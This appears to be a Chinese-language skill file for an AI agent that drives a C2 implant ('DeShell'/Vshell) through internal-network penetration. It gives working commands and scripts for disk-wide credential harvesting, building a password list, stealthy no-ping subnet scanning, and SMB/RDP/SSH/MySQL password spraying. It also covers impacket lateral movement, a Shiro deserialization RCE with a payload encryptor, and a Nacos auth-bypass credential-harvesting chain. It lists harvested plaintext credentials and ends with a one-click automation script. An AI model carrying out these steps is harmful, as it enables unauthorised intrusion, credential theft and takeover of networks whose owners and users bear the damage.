---
name: desshell-lateral
description: >-
  DeShell C2 驱动内网渗透：端口/进程→searchall64配置采集→pass.txt密码本→fs.exe -np资产扫描→密码喷洒/横向
  2026-07-09 追加: Nacos利用链/隧道架构避坑/直连优先/Web服务凭据收割
---

# desshell-lateral: 内网渗透标准作业流程

> **核心逻辑:** 进内网第一步永远是看端口→找进程→搜配置→取密码→扫网段→喷密码
>
> **两条路线:**
> 1. 工具传 agent，本地 `ipconfig` 解网段，`fs.exe -np` 扫C段（隐蔽）
> 2. 本机建 SOCKS5 隧道，Yakit MCP / proxychains 透过去扫（可控）
>
> **⚠️ 重要教训日志:** 见 [复盘反思.md](./复盘反思.md) — 记录了本技能开发过程中的所有踩坑经验

---

## 零、C2 操作核心原则

### 两个 API 必须分清

| API | 用途 | 特点 |
|-----|------|------|
| `/api/terminal/shell` | 短命令（whoami, type, echo） | ⏳ **同步** — 等执行完才返回 |
| `/api/terminal/exec` | 耗时命令（扫描、上传） | ⚡ **异步** — 发送即返回 `{"sent":true}` |

```bash
# ✅ 快速查询用 shell
curl -s -H "Content-Type: application/json" \
  -d '{"id":"3","command":"whoami"}' \
  http://127.0.0.1:8080/api/terminal/shell

# ✅ 耗时任务用 exec（不阻塞后续命令）
curl -s -H "Content-Type: application/json" \
  -d '{"clientId":3,"command":"start /b C:\\fs.exe -h 192.168.1.0/24 -np"}' \
  http://127.0.0.1:8080/api/terminal/exec

# ❌ 不要 kill cmd.exe 来"重置"shell — 会彻底搞坏 agent 状态
```

### 文件路径原则

```python
# ✅ 永远用正斜杠
path = 'C:/Users/Administrator/xxx'
# ❌ 不要用反斜杠，会被 Python 转义吃掉
path = 'C:\\Users\\Administrator\\xxx'
```

### 快速执行 Python 代码

```bash
# 用 heredoc，不要写文件再执行
python3 << 'PYEOF'
import httpx; r=httpx.post(...)
print(r.json().get('result',''))
PYEOF

# 或单行用 -c
python3 -c "import httpx; r=httpx.post('http://127.0.0.1:8080/api/terminal/shell',headers={'Authorization':'Bearer vshell-admin-token','Content-Type':'application/json'},json={'id':'3','command':'whoami'}); print(r.json().get('result',''))"
```

---

## 零、前置准备

```bash
# 确认 agent
desshell_list_clients

# 上传工具到 agent（后续 phase 要用）
desshell_upload_file client_id=<CID> local_path="D:\BaiduNetdiskDownload\desktop\000\后渗透\mcp\fs.exe" remote_path="%TEMP%\fs.exe"
desshell_upload_file client_id=<CID> local_path="D:\BaiduNetdiskDownload\desktop\000\后渗透\mcp\searchall64.exe" remote_path="%TEMP%\searchall64.exe"
```

---

## 一、Phase 1: 端口 → 进程 → 文件定位

**核心: 看本机开了什么、跑着什么、文件在哪**

```bash
# 1. 看所有监听端口 + PID
desshell_exec_cmd client_id=<CID> command="netstat -ano | findstr LISTENING"

# 2. 看进程路径（定位文件位置）
desshell_exec_cmd client_id=<CID> command="tasklist /V"
desshell_exec_cmd client_id=<CID> command="wmic process get processid,executablepath,name"

# 3. 结果解读示例（根据实际输出调整）:
#    TCP 0.0.0.0:3306 → PID 5984 → MySQL
#    TCP 0.0.0.0:80   → PID 7384 → phpStudy/Apache/Nginx
#    TCP 0.0.0.0:808  → PID 1620 → Tomcat/Java 应用
#    TCP 0.0.0.0:3389 → PID 1880 → RDP
```

---

## 二、Phase 2: searchall64 全盘敏感信息采集

**核心: 端口对应的服务进程 → 找它的配置文件**

```bash
# 1. searchall64 全盘梭（一次搞定所有密码/配置/secret/key）
desshell_exec_cmd client_id=<CID> command="%TEMP%\searchall64.exe search -p C:\"
```

searchall64 会自动搜:
- 数据库配置 (`database.php`, `my.ini`, `web.config`, `application.yml`)
- 密码文件 (`pass`, `password`, `secret`, `key` 关键词)
- 各类配置文件 (`.env`, `.properties`, `config.*`)
- Session/Token 文件
- JDBC 连接串

**有针对性的补充（根据 Phase 1 发现的端口/进程）:**

```bash
# 如果有 MySQL (3306)
desshell_exec_cmd client_id=<CID> command="type C:\phpstudy_pro\Extensions\MySQL*\my.ini 2>nul"

# 如果有 Web (80/8080)
desshell_exec_cmd client_id=<CID> command="dir /s /b C:\phpstudy_pro\WWW\*config* 2>nul"
desshell_exec_cmd client_id=<CID> command="type C:\phpstudy_pro\WWW\cms\config\database.php 2>nul"

# 如果有 API 服务
desshell_exec_cmd client_id=<CID> command="dir /s /b C:\*.properties 2>nul"
desshell_exec_cmd client_id=<CID> command="dir /s /b C:\application*.yml 2>nul"

# 如果有 Java 应用
desshell_exec_cmd client_id=<CID> command="dir /s /b C:\*.jar 2>nul"
```

---

## 三、Phase 3: 提取密码 → pass.txt

**核心: searchall64 结果中提取密码，创建密码本供后续密码喷洒**

```bash
# 查看 searchall64 结果中带 password/secret/key 的行
desshell_exec_cmd client_id=<CID> command="findstr /m /s /i password C:\*.txt 2>nul | findstr searchall"
```

**密码本 pass.txt 自动提取逻辑（用 Python 脚本）:**

```python
# extract_passwords.py — 从收集结果提取密码 → pass.txt
import re, json, sys

# 常见密码匹配模式
PASSWORD_PATTERNS = [
    r'(?i)(password|passwd|pwd|db_password|jdbc_password)\s*[=:]\s*["\']?([^"\'\s;]+)',
    r'(?i)(secret|secret_key|api_key|token)\s*[=:]\s*["\']?([^"\'\s;]+)',
    r'(?i)(jdbc:mysql://[^\s"\']+)',
    r'(?i)(redis://[^\s"\']+)',
    r'(?i)(mongodb://[^\s"\']+)',
]

def extract_passwords(text: str) -> list:
    passwords = []
    for pattern in PASSWORD_PATTERNS:
        for m in re.finditer(pattern, text):
            pwd = m.group(2) if m.lastindex >= 2 else m.group(1)
            if 4 < len(pwd) < 100 and ' ' not in pwd:
                passwords.append(pwd.strip().rstrip(';,'))
    return list(set(passwords))

# 读取 searchall64 输出 / 配置文件内容 → 提取
all_passwords = extract_passwords(sys.stdin.read())

# 去重 + 保存
with open('pass.txt', 'w') as f:
    f.write('\n'.join(sorted(all_passwords)))

# 追加常见弱口令
WEAK_PASSWORDS = [
    'admin', 'admin123', 'admin@123', 'Admin@123', 'Admin123',
    'root', 'root123', 'root@123',
    '123456', '12345678', 'password', 'P@ssw0rd', 'Passw0rd',
    'test', 'test123',
]
with open('pass.txt', 'a') as f:
    f.write('\n'.join(WEAK_PASSWORDS))

print(f"[+] pass.txt 已生成, {len(all_passwords)} 个提取密码 + {len(WEAK_PASSWORDS)} 个弱口令")
```

使用:
```bash
python3 extract_passwords.py < searchall64_output.txt > pass.txt

# pass.txt 内容示例:
Admin@123
Bigscreen@2019
root
jdbc:mysql://192.168.1.10:3306/db
redis://:password@192.168.1.20:6379
admin@123
P@ssw0rd123
```

---

## 四、Phase 4: fs.exe -np 内网资产扫描

**核心: -np 无ping探测（隐蔽），根据 ipconfig 结果确定网段**

### 方案 A: agent 本地执行（推荐）

```bash
# 1. 先看当前有哪些网段
desshell_exec_cmd client_id=<CID> command="ipconfig"

# 2. 假设看到 192.168.191.x 和 192.168.80.x → 分别扫

# 无ping、无爆破、无poc — 纯端口存活探测（最隐蔽）
desshell_exec_cmd client_id=<CID> command="%TEMP%\fs.exe -h 192.168.191.0/24 -np"

# MS17-010 专项（445 漏洞高发）
desshell_exec_cmd client_id=<CID> command="%TEMP%\fs.exe -h 192.168.191.0/24 -np -m ms17010"

# 扫另一个网段
desshell_exec_cmd client_id=<CID> command="%TEMP%\fs.exe -h 192.168.80.0/24 -np"
```

**为什么 -np:**
- 普通扫描会先 ICMP ping 探测存活 → 流量特征明显
- `-np` 直接对每个 IP 扫端口 → 不产生 ping 包 → 更隐蔽
- 在内网中被 HIDS/IPS 发现的概率大幅降低

### 方案 B: SOCKS5 隧道（本机扫）

```bash
# 1. 建隧道
desshell_start_socks5 client_id=<CID> port=1080

# 2. 本机通过 proxychains 扫
proxychains nmap -sT -Pn -p 80,135,445,3306,3389,8080 192.168.191.0/24

# 3. 或本机 fs.exe 通过隧道扫
proxychains fs.exe -h 192.168.191.0/24 -np

# 4. 完事关隧道
desshell_stop_socks5 port=1080
```

---

## 五、Phase 5: 密码喷洒 + 横向移动

```bash
# 用 Phase 3 提取的 pass.txt 喷洒
proxychains crackmapexec smb 192.168.191.0/24 -u users.txt -p pass.txt
proxychains crowbar -b rdp -s 192.168.191.0/24 -u administrator -C pass.txt
proxychains hydra -L users.txt -P pass.txt ssh://192.168.191.128
proxychains hydra -l root -P pass.txt mysql://192.168.191.128
```

### 横向方法速查

| 凭证类型 | 方法 | 命令 |
|---------|------|------|
| 明文密码 | smbexec | `impacket-smbexec "admin:pass@ip"` |
| 明文密码 | wmiexec | `impacket-wmiexec "admin:pass@ip"` |
| 明文密码 | dcomexec | `impacket-dcomexec "admin:pass@ip"` |
| NTLM Hash | PTH-smbexec | `impacket-smbexec -hashes :hash "admin@ip"` |
| NTLM Hash | PTH-wmiexec | `impacket-wmiexec -hashes :hash "admin@ip"` |

---

## 六、Phase 6: Shiro 反序列化利用

> 发现 RuoYi/Spring Boot/Shiro 后最快拿 RCE 的路径。

### 6.1 确认 Shiro

```bash
curl -s --socks5 127.0.0.1:1080 -D- -b "rememberMe=test" "http://target/login" | grep -i "set-cookie"
# → rememberMe=deleteMe  ✅ Shiro 活跃
```

### 6.2 找 Shiro key — 反编译 jar，不要自己猜

```bash
# 方法 A: 有文件读漏洞 → 拖 jar → 反编译
curl -s --socks5 127.0.0.1:1080 -o app.jar "http://target/common/download?fileName=../BOOT-INF/classes/application.yml"
mkdir -p extract && cd extract && jar xf ../app.jar
javap -c -p BOOT-INF/classes/.../ShiroConfig.class 2>/dev/null | grep "String.*=="
# → fCq+/xW488hMTCD+cmJ3aQ==

# 方法 B: 已知 ShiroConfig.class 路径，直接从响应找
curl -s --socks5 127.0.0.1:1080 "http://target/common/download/resource?resource=/profile/../../BOOT-INF/classes/.../ShiroConfig.class" -o ShiroConfig.class
javap -c -p ShiroConfig.class | grep "String.*=="
```

### 6.3 打 RCE

```bash
# 1. 生成 payload
java -jar ysoserial-all.jar CommonsBeanutils1 "ping 192.168.80.1" > /tmp/payload.bin

# 2. 用 Java 加密（不要用 Python 加密！）
cat > /tmp/Enc.java << 'EOF'
import java.util.Base64;
import javax.crypto.Cipher;
import javax.crypto.spec.*;
public class Enc {
    public static void main(String[] a) throws Exception {
        byte[] k=Base64.getDecoder().decode(a[0]);
        byte[] p=java.nio.file.Files.readAllBytes(java.nio.file.Paths.get(a[1]));
        Cipher c=Cipher.getInstance("AES/CBC/PKCS5Padding");
        byte[] iv=new byte[16]; new java.security.SecureRandom().nextBytes(iv);
        c.init(Cipher.ENCRYPT_MODE, new SecretKeySpec(k,"AES"), new IvParameterSpec(iv));
        byte[] ct=c.doFinal(p);
        byte[] o=new byte[16+ct.length]; System.arraycopy(iv,0,o,0,16); System.arraycopy(ct,0,o,16,ct.length);
        System.out.print(Base64.getEncoder().encodeToString(o));
    }
}
EOF
javac /tmp/Enc.java -d /tmp/
RM=$(java -cp /tmp Enc "fCq+/xW488hMTCD+cmJ3aQ==" /tmp/payload.bin)

# 3. 发送
curl -s --socks5 127.0.0.1:1080 -b "rememberMe=$RM" "http://target/login"

# 4. 验证
curl -s -H "Content-Type: application/json" \
  -d '{"id":"3","command":"type C:/pwned_flag.txt"}' \
  http://127.0.0.1:8080/api/terminal/shell
```

---

## 七、2026-07-09 实战经验追加：Nacos利用 + 隧道避坑

### 🔥 新发现：Nacos 利用链

**场景：** fscan 发现目标开放 8848 端口 + 标记 Nacos。

**利用流程（两步）：**

```
Step 1: CVE-2021-29441 认证绕过
  curl -H 'User-Agent: Nacos-Server' \
    'http://target:8848/nacos/v1/auth/users?pageNo=1&pageSize=10'
  → 拿到全部用户（含 bcrypt 密码哈希）

Step 2: 默认密码登录
  curl -X POST 'http://target:8848/nacos/v1/auth/login' \
    -d 'username=nacos&password=nacos'
  → {"accessToken":"eyJhbGciOiJIUzI1NiJ9...","globalAdmin":false}

Step 3: 读配置 → 凭据收割
  curl 'http://target:8848/nacos/v1/cs/configs?accessToken=TOKEN&search=blur'
  → 遍历所有配置，提取数据库密码、API Key、第三方服务凭证

Step 4: 写配置 → RCE 前置条件
  curl -X POST 'http://target:8848/nacos/v1/cs/configs' \
    -d 'accessToken=TOKEN&dataId=test&group=DEFAULT_GROUP&content=...'
  → 返回"true"即为可写（可配Spring YAML RCE）
```

**典型实战发现（本机内网）：**

```yaml
# 从 Nacos 配置"核心生产网"提取的凭据：
bastion-host:     http://192.168.80.148:88  admin/Pqzm@123
honeypot:         https://10.83.3.3:4433    admin/HFish2021
waf:              https://10.83.3.3:9443    admin/bZOC7MFx
situation-aware:  http://10.83.3.3:18080    admin/LoginLY@2016
```

> **关键经验：** Nacos 常常用默认密码 `nacos/nacos`，配置里往往躺着全套内网服务的明文凭证。一次登录 = 收割全内网。

---

### 🔥 隧道避坑：SOCKS5 走 Agent，不是走 C2

**常见误解：**
```
C2(192.168.80.138:1080) ─SOCKS5→ 直接可达 192.168.80.148  ❌
```

**实际架构：**
```
本机 ─→ C2(192.168.80.138:1080) ─→ Agent(IP可变) ─→ 目标
                                          ↑ 流量从 Agent 出去，不是 C2
```

**关键结论：**
- SOCKS5 隧道端口在 C2 上，但 **出口是 Agent 的 IP**
- Agent 能 ping 通目标 ≠ Agent 能 TCP 通目标（防火墙可能只拦 TCP 不拦 ICMP）
- Agent IP 变了（旧 Agent 离线、新 Agent APIPA 地址）→ 隧道失效
- **本机如果有 VMnet/NAT 直连目标网段，优先直接打，不绕隧道**

**实战教训（2026-07-09）：**

```
Agent 85 (192.168.80.1) → fscan 扫到 192.168.80.148 全端口开放 ✅
Agent 85 离线后，Agent 86 (169.254.250.242 APIPA) 上线
  → ping 通 148 ✅
  → TCP 全超时 (防火墙拦了) ❌
  → 建的 SOCKS5 隧道对 148 无效 ❌

但本机(192.168.80.1)通过 VMnet8 直连 148:
  → curl http://192.168.80.148:8848/nacos/ → Nacos 首页 🎉
  → curl http://192.168.80.148:88/ → 堡垒机
```

---

### 🔥 Web 服务凭据收割优先级

fscan 扫出开放端口后，按优先级探各端口：

| 端口 | 常见服务 | 凭证来源 |
|------|---------|---------|
| 8848 | Nacos | 默认密码 + 配置泄露 |
| 8080 | 禅道/Jenkins/Tomcat | Nacos配置 / 密码喷洒 |
| 3306 | MySQL | fscan 直接爆 root/root |
| 22 | SSH | fscan 直接爆 root/123456 |
| 80/443/88 | 各种Web | Nacos配置 / 全局搜索 |
| 6379 | Redis | 空密码 / weak |

**工作流：**
```
1. fscan 扫出开放端口
2. 本机直连各端口看 HTTP 页面
3. 发现 Nacos → 套 Nacos 利用链 → 收割配置中所有凭证
4. 用收割的凭证登录各 Web 服务
5. 用 MySQL/SSH 凭证直接进数据库/系统
```

---

## 八、复盘核心原则

| 场景 | 正确做法 | 错误做法 |
|------|---------|---------|
| 耗时任务 | `/api/terminal/exec` 异步 | `/api/terminal/shell` 同步阻塞 |
| Shiro key | 反编译 jar 直接读 | Python AES 猜 key |
| 加密 payload | Java Cipher 原生加密 | Python Crypto 库（细节不一致） |
| 路径写法 | 正斜杠 `C:/xxx` | 反斜杠 `C:\\xxx` 被转义 |
| MySQL 查询 | 写 SQL 文件重定向 | 命令行 `-e "SELECT"` 引号被吃 |
| GUI 工具 | 默认不可用 | 浪费时间等弹窗 |
| Yakit fuzztag | 单条发或 `fuzzTagMode: standard` | 硬编码 Content-Length |
| **SOCKS5 隧道** | 先试本机直连，不通再建隧道 | 以为隧道走C2出去 = 万能 |
| **Nacos 信息收集** | 先试 `User-Agent: Nacos-Server` 绕过 | 直接放弃 403 |
| **凭据收割** | Nacos 配置 → 全内网核心服务凭证 | 只在目标服务器上搜配置文件 |
| **Agent 网段判断** | 查 agent IP 是否真能TCP到达目标 | ping 通 = 可达 |
| **Go POC分析** | 本地抓包HTTP请求逆向真实流程 | 猜参数白打 |
| **RCE payload格式** | 试 `; #` 和 `` `cmd` `` 两种 | 只用一种放弃 |
| **远程命令输出读** | 写文件→base64→回读 | 等HTTP直接返回 |
| **大文件上传** | Vshell /api/file/upload multipart直传 | base64分段传到天荒地老 |
| **file/cat格式** | `{"path":"C:/","target":"r.txt"}` | `{"path":"C:/r.txt"}` — 文件不存在 |
| **容器RCE局限** | 容器内exec()受限、可能不出网 | 以为RCE=万能 |

---

## 九、完整自动化脚本

```python
# lateral_full.py — 一键全流程: 端口→搜索→密码→扫描→喷洒
import httpx, sys, time, json, re
from pathlib import Path
sys.stdout.reconfigure(encoding='utf-8')

TOKEN = 'vshell-admin-token'; URL = 'http://127.0.0.1:8080'
H = {'Authorization': f'Bearer {TOKEN}', 'Content-Type': 'application/json'}
CID = int(sys.argv[1]) if len(sys.argv) > 1 else 3

def run(cmd, desc, timeout=120):
    r = httpx.post(f'{URL}/api/terminal/shell', headers=H,
                   json={'id': str(CID), 'command': cmd}, timeout=timeout)
    res = r.json().get('result','') or r.json().get('message','')
    print(f'[+] {desc}')
    print(res[:1500])
    if len(res) > 1500: print(f'  ...({len(res)}字)')
    time.sleep(0.5)
    return res

# 0. 上传工具
print('=== 上传工具 ===')
_ = run(f'curl -s -o %TEMP%\\fs.exe "{URL}/api/v1/download?name=fs.exe"', 'fs.exe')
_ = run(f'curl -s -o %TEMP%\\searchall64.exe "{URL}/api/v1/download?name=searchall64.exe"', 'searchall64.exe')

# 1. 端口 + 进程
print('\n=== Phase 1: 端口/进程 ===')
ports = run('netstat -ano | findstr LISTENING', '监听端口')
procs = run('wmic process get processid,executablepath,name', '进程路径')
hostname = run('hostname', '主机名')
whoami = run('whoami', '当前用户')

# 2. searchall64 全盘搜
print('\n=== Phase 2: searchall64 全盘敏感信息搜索 ===')
search_result = run('%TEMP%\\searchall64.exe search -p C:\\', 'searchall64扫描中...', timeout=180)

# 3. 提取密码 → pass.txt
print('\n=== Phase 3: 提取密码 → pass.txt ===')
PWD_PATTERNS = [
    r'(?i)(password|passwd|pwd|db_pwd)\s*[=:>]\s*["\']?([^"\'\s;]+)',
    r'(?i)(secret|api_key|token)\s*[=:>]\s*["\']?([^"\'\s;]+)',
    r'jdbc:mysql://[^"\'\s]+',
    r'(?i)([\w._-]+@[\w.-]+):([^@\s]+)',
]
pws = set()
for pat in PWD_PATTERNS:
    for m in re.finditer(pat, search_result):
        p = m.group(2) if m.lastindex >= 2 else m.group(0).strip()
        if 4 < len(p) < 100: pws.add(p)

WEAK = ['admin','admin123','Admin@123','root','root@123','123456','P@ssw0rd']
all_pw = sorted(pws) + WEAK
Path('pass.txt').write_text('\n'.join(all_pw), encoding='utf-8')
print(f'  pass.txt → {len(pws)} 个提取 + {len(WEAK)} 个弱口令')

# 4. 获取网段 → fs.exe 扫描
print('\n=== Phase 4: 内网资产扫描 ===')
ipcfg = run('ipconfig', '获取网段')
subnets = set(re.findall(r'IPv4.*?(\d+\.\d+\.\d+)\.', ipcfg))
for subnet in sorted(subnets):
    print(f'\n  扫描 {subnet}.0/24 ...')
    result = run(f'%TEMP%\\fs.exe -h {subnet}.0/24 -np', f'{subnet}.0/24', timeout=180)
    # 提取存活主机
    for line in result.split('\n'):
        if '->' in line or '_online' in line.lower() or 'open' in line.lower():
            print(f'    {line.strip()}')

print(f'\n[DONE] 结果保存: pass.txt ({len(all_pw)} 个密码)\n下一步: 用 pass.txt 密码喷洒')
```

---

## 十、输出产物

```
lateral_results/
├── 1-ports.txt           # netstat + 进程列表
├── 2-searchall64.txt     # searchall64 全盘扫描结果
├── 3-configs/            # 关键配置文件（按服务分类）
│   ├── mysql.ini
│   ├── database.php
│   └── application.yml
├── 4-pass.txt            # ★ 密码本（核心产物，供喷洒用）
├── 5-scan_191.txt        # fs.exe -np 扫描结果
├── 5-scan_80.txt
└── 6-summary.json        # 结构化摘要
```
